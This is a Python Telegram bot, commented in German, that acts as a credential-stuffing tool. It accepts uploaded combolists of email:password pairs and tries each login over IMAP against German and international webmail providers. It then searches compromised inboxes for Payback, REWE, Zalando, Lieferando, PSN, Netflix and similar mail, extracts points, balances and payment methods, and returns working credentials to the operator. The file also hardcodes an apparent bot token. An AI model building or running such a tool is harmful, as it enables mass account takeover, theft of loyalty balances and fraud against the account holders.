import os
import io
import re
import json
import time
import sqlite3
import secrets
import threading
import imaplib
import email
import requests
from datetime import datetime
from email.header import decode_header
from concurrent.futures import ThreadPoolExecutor
from fastapi import FastAPI, Request, Response

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    PDF_OK = False

# ==========================================
# CONFIG (BITTE HIER EINTRAGEN)
# ==========================================
BOT_TOKEN = "9047443624:AAHC7YDdsOT5AKzJviUwZkYP1Tj8NR2piFk"
OWNER_TG_ID = 9237076272
RENDER_URL = "https://DEIN-APP-NAME.onrender.com" # <--- Deine Render URL hier eintragen

FIXED_SERVERS = {
    "web.de": "imap.web.de", "gmx.de": "imap.gmx.net", "gmx.net": "imap.gmx.net",
    "t-online.de": "secureimap.t-online.de", "freenet.de": "mx.freenet.de",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
    "outlook.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
    "live.de": "outlook.office365.com", "aol.com": "imap.aol.com",
    "alice.de": "imap.alice-dsl.net", "o2mail.de": "imap.alice-dsl.net"
}

MODES = {
    "1": {"name": "PAYBACK", "target": "payback", "type": "points"},
    "2": {"name": "McDONALD'S", "target": "mcdonalds", "type": "points"},
    "3": {"name": "REWE", "target": "rewe.de", "type": "rewe"},
    "4": {"name": "ZALANDO", "target": "zalando.de", "type": "order"},
    "5": {"name": "LIEFERANDO", "target": "no-reply@lieferando.de", "type": "delivery"},
    "6": {"name": "WOLT", "target": "wolt.com", "type": "delivery"},
    "7": {"name": "PSN", "target": "playstation.com", "type": "receipt"},
    "8": {"name": "NETFLIX", "target": "netflix.com", "type": "subscription"},
    "9": {"name": "ALLES", "target": "ALL", "type": "all"}
}

app = FastAPI()

# ==========================================
# DATENBANK & TELEGRAM HELPER
# ==========================================
def get_db():
    conn = sqlite3.connect("checker.db", timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER, 
            mode TEXT, email TEXT, password TEXT, extra TEXT, created_at TEXT)""")

def tg_api(method, payload=None, files=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            return requests.post(url, data=payload, files=files, timeout=30).json()
        else:
            data = json.dumps(payload).encode()
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
    except Exception as e: 
        print(f"TG API Fehler: {e}")
        return {}

def tg_send_msg(chat_id, text, kb=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("sendMessage", payload)

def tg_send_file(chat_id, filepath, caption=""):
    if not os.path.exists(filepath): return
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except: pass

# ==========================================
# CHECK LOGIK
# ==========================================
def get_imap_server(e):
    try: d = e.split("@", 1)[1].lower()
    except: return None
    return FIXED_SERVERS.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        return "".join(p.decode(enc or "utf-8", errors="ignore") if isinstance(p, bytes) else p for p, enc in parts)
    except: return str(s or "")

def get_body_and_pdfs(msg):
    text, pdfs = "", []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try: text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except: pass
                elif fn and fn.lower().endswith(".pdf"):
                    try: pdfs.append(part.get_payload(decode=True))
                    except: pass
        else:
            try: text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except: pass
    except: pass
    return text, pdfs

def clean_html(text):
    if not text: return ""
    t = re.sub(r"<[^>]+>", " ", text)
    t = t.replace("&nbsp;", " ").replace("&euro;", "EUR").replace("\u00a0", " ")
    return re.sub(r"\s+", " ", t).strip()

def analyze_rewe(full_text):
    m = re.search(r"(?:Aktuelles\s+)?Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})", full_text, re.I)
    if m: return f"{float(m.group(1).replace(',', '.')):.2f} EUR"
    return None

def analyze_order_smart(full_text):
    text = full_text.lower()
    spam_words = ["newsletter", "abmelden", "unsubscribe", "rabatt auf", "nur für kurze zeit", "jetzt entdecken"]
    if any(w in text for w in spam_words) and "bestell" not in text:
        return None

    score = 0
    if "bestell" in text or "order" in text: score += 2
    if "rechnung" in text or "invoice" in text: score += 2
    if "versand" in text or "lieferung" in text: score += 1
    if "bezahlt" in text or "zahlung" in text: score += 2
    
    amount = None
    m = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    if m: amount = m.group(1) + " EUR"

    if score >= 3: return amount if amount else "Bestellung gefunden"
    return None

def analyze_delivery(full_text):
    text = full_text.lower()
    pay_method = "Unbekannt"
    if "bar" in text or "cash" in text: pay_method = "Bar"
    elif "paypal" in text: pay_method = "PayPal"
    elif "kreditkarte" in text or "visa" in text or "mastercard" in text: pay_method = "Karte"
    
    amt_match = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    amt = amt_match.group(1) + " EUR" if amt_match else ""
    
    if "bestell" in text or "order" in text or "lieferung" in text:
        return f"{amt} ({pay_method})"
    return None

def analyze_points(full_text):
    m = re.search(r"([0-9\.]+)\s*(?:°P|Punkte)", full_text, re.I)
    if m: return f"{m.group(1)} Pkt"
    return None

def check_account(e, p, mode_key, retries=2):
    config = MODES[mode_key]
    server = get_imap_server(e)
    if not server: return e, p, False, "Unsupported", None

    for attempt in range(retries):
        try:
            imap = imaplib.IMAP4_SSL(server, timeout=15)
            imap.login(e, p)
            imap.select("inbox")
            break
        except imaplib.IMAP4.error:
            return e, p, False, "Bad Login", None
        except Exception:
            if attempt == retries - 1: return e, p, False, "Server Block/Timeout", None
            time.sleep(2)

    check_list = [mode_key] if config["name"] != "ALLES" else list(MODES.keys())[:-1]

    for m_key in check_list:
        cfg = MODES[m_key]
        try:
            status, messages = imap.search(None, f'(FROM "{cfg["target"]}")')
            if status == "OK" and messages[0]:
                mail_ids = messages[0].split()
                latest_id = mail_ids[-1]
                status, msg_data = imap.fetch(latest_id, '(RFC822)')
                for response_part in msg_data:
                    if isinstance(response_part, tuple):
                        msg = email.message_from_bytes(response_part[1])
                        body, pdfs = get_body_and_pdfs(msg)
                        full_text = clean_html(body)
                        
                        val = None
                        if cfg["type"] == "rewe": val = analyze_rewe(full_text)
                        elif cfg["type"] == "order": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "delivery": val = analyze_delivery(full_text)
                        elif cfg["type"] == "points": val = analyze_points(full_text)
                        elif cfg["type"] == "receipt": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "subscription": val = analyze_order_smart(full_text)

                        if val:
                            try: imap.logout()
                            except: pass
                            return e, p, True, val, cfg["name"]
        except: pass
    try: imap.logout()
    except: pass
    return e, p, False, "Keine Mail", None

# ==========================================
# JOB AUSFÜHRUNG
# ==========================================
ACTIVE_JOBS = {}

def run_job(job_id, tg_id, mode, accounts, status_msg_id):
    ACTIVE_JOBS[job_id] = {"stop": False, "stats": {"checked": 0, "hits": 0}, "start_time": time.time()}
    hits_file = f"hits_{job_id}_{mode}.txt"
    open(hits_file, "w").close()

    def worker(e, p):
        if ACTIVE_JOBS[job_id]["stop"]: return
        try:
            _, _, hit, extra, service = check_account(e, p, mode)
        except: hit, extra, service = False, "Fehler", None
            
        with threading.Lock():
            ACTIVE_JOBS[job_id]["stats"]["checked"] += 1
            if hit:
                ACTIVE_JOBS[job_id]["stats"]["hits"] += 1
                line = f"{e}:{p} | {service.upper()} | {extra}"
                with open(hits_file, "a", encoding="utf-8") as f: f.write(line + "\n")
                with get_db() as c:
                    c.execute("INSERT INTO hits (tg_id, mode, email, password, extra, created_at) VALUES (?,?,?,?,?,?)",
                              (tg_id, service, e, p, extra, datetime.utcnow().isoformat()))

    with ThreadPoolExecutor(max_workers=20) as ex:
        futs = [ex.submit(worker, e, p) for e, p in accounts]
        last_update = time.time()
        while any(not f.done() for f in futs):
            time.sleep(1)
            if ACTIVE_JOBS[job_id]["stop"]: break
            
            if time.time() - last_update > 5:
                last_update = time.time()
                s = ACTIVE_JOBS[job_id]["stats"]
                pct = (s["checked"] / len(accounts)) * 100 if accounts else 0
                text = (f"📊 <b>Job #{job_id}</b> ({mode})\n\n"
                        f"Progress: {s['checked']}/{len(accounts)} ({pct:.1f}%)\n"
                        f"Hits: <b>{s['hits']}</b>")
                if status_msg_id:
                    tg_api("editMessageText", {"chat_id": tg_id, "message_id": status_msg_id, "text": text, "parse_mode": "HTML"})
                    
    s = ACTIVE_JOBS[job_id]["stats"]
    final_text = f"✅ <b>Job #{job_id} beendet!</b>\n\nGeprüft: {s['checked']}\nHits: <b>{s['hits']}</b>"
    if status_msg_id:
        tg_api("editMessageText", {"chat_id": tg_id, "message_id": status_msg_id, "text": final_text, "parse_mode": "HTML"})
        
    if s["hits"] > 0:
        tg_send_file(tg_id, hits_file, caption=f"🎯 Hits für {mode}")
        
    del ACTIVE_JOBS[job_id]

USER_STATE = {}

# ==========================================
# FASTAPI WEBHOOK FÜR RENDER
# ==========================================
@app.on_event("startup")
async def startup_event():
    init_db()
    # Setze den Webhook bei Telegram
    webhook_url = f"{RENDER_URL}/webhook"
    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")
        print(f"Webhook gesetzt auf: {webhook_url}")
    except Exception as e:
        print(f"Fehler beim Setzen des Webhooks: {e}")

@app.post("/webhook")
async def telegram_webhook(request: Request):
    upd = await request.json()
    
    if "message" in upd:
        msg = upd["message"]
        chat_id = msg["chat"]["id"]
        text = msg.get("text", "")
        
        if text.startswith("/start"):
            tg_send_msg(chat_id, "👋 Schick mir eine .txt Combolist.")
            
        elif "document" in msg:
            doc = msg["document"]
            file_id = doc["file_id"]
            tg_send_msg(chat_id, "📥 Datei empfangen. Lade herunter...")
            try:
                f_res = tg_api("getFile", {"file_id": file_id})
                f_path = f_res["result"]["file_path"]
                dl_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}"
                urllib.request.urlretrieve(dl_url, "temp_combo.txt")
                
                accounts = []
                with open("temp_combo.txt", "r", errors="ignore") as f:
                    for line in f:
                        if "@" in line and ":" in line:
                            parts = line.strip().split(":", 1)
                            if len(parts) == 2 and len(parts[0]) > 3 and len(parts[1]) > 0:
                                accounts.append((parts[0].strip(), parts[1].strip()))
                            
                if not accounts:
                    tg_send_msg(chat_id, "❌ Keine validen Accounts gefunden (Müll gefiltert).")
                    return {"ok": True}
                    
                USER_STATE[chat_id] = {"accounts": accounts}
                
                modes = list(MODES.keys())
                kb = []
                for i in range(0, len(modes), 2):
                    row = [{"text": MODES[m]["name"], "callback_data": f"mode_{m}"} for m in modes[i:i+2]]
                    kb.append(row)
                    
                tg_send_msg(chat_id, f"✅ {len(accounts)} valide Accounts geladen.\nWähle den Modus:", kb)
            except Exception as e:
                tg_send_msg(chat_id, f"❌ Fehler: {e}")
                
    elif "callback_query" in upd:
        cb = upd["callback_query"]
        data = cb["data"]
        chat_id = cb["message"]["chat"]["id"]
        
        if data.startswith("mode_"):
            mode = data.replace("mode_", "")
            if chat_id in USER_STATE:
                accounts = USER_STATE[chat_id]["accounts"]
                del USER_STATE[chat_id]
                
                job_id = secrets.token_hex(3)
                res = tg_send_msg(chat_id, "⏳ Starte Check...")
                status_msg_id = res.get("result", {}).get("message_id")
                
                threading.Thread(target=run_job, args=(job_id, chat_id, mode, accounts, status_msg_id)).start()

    return {"ok": True}

@app.get("/")
def read_root():
    return {"status": "Bot is running"}
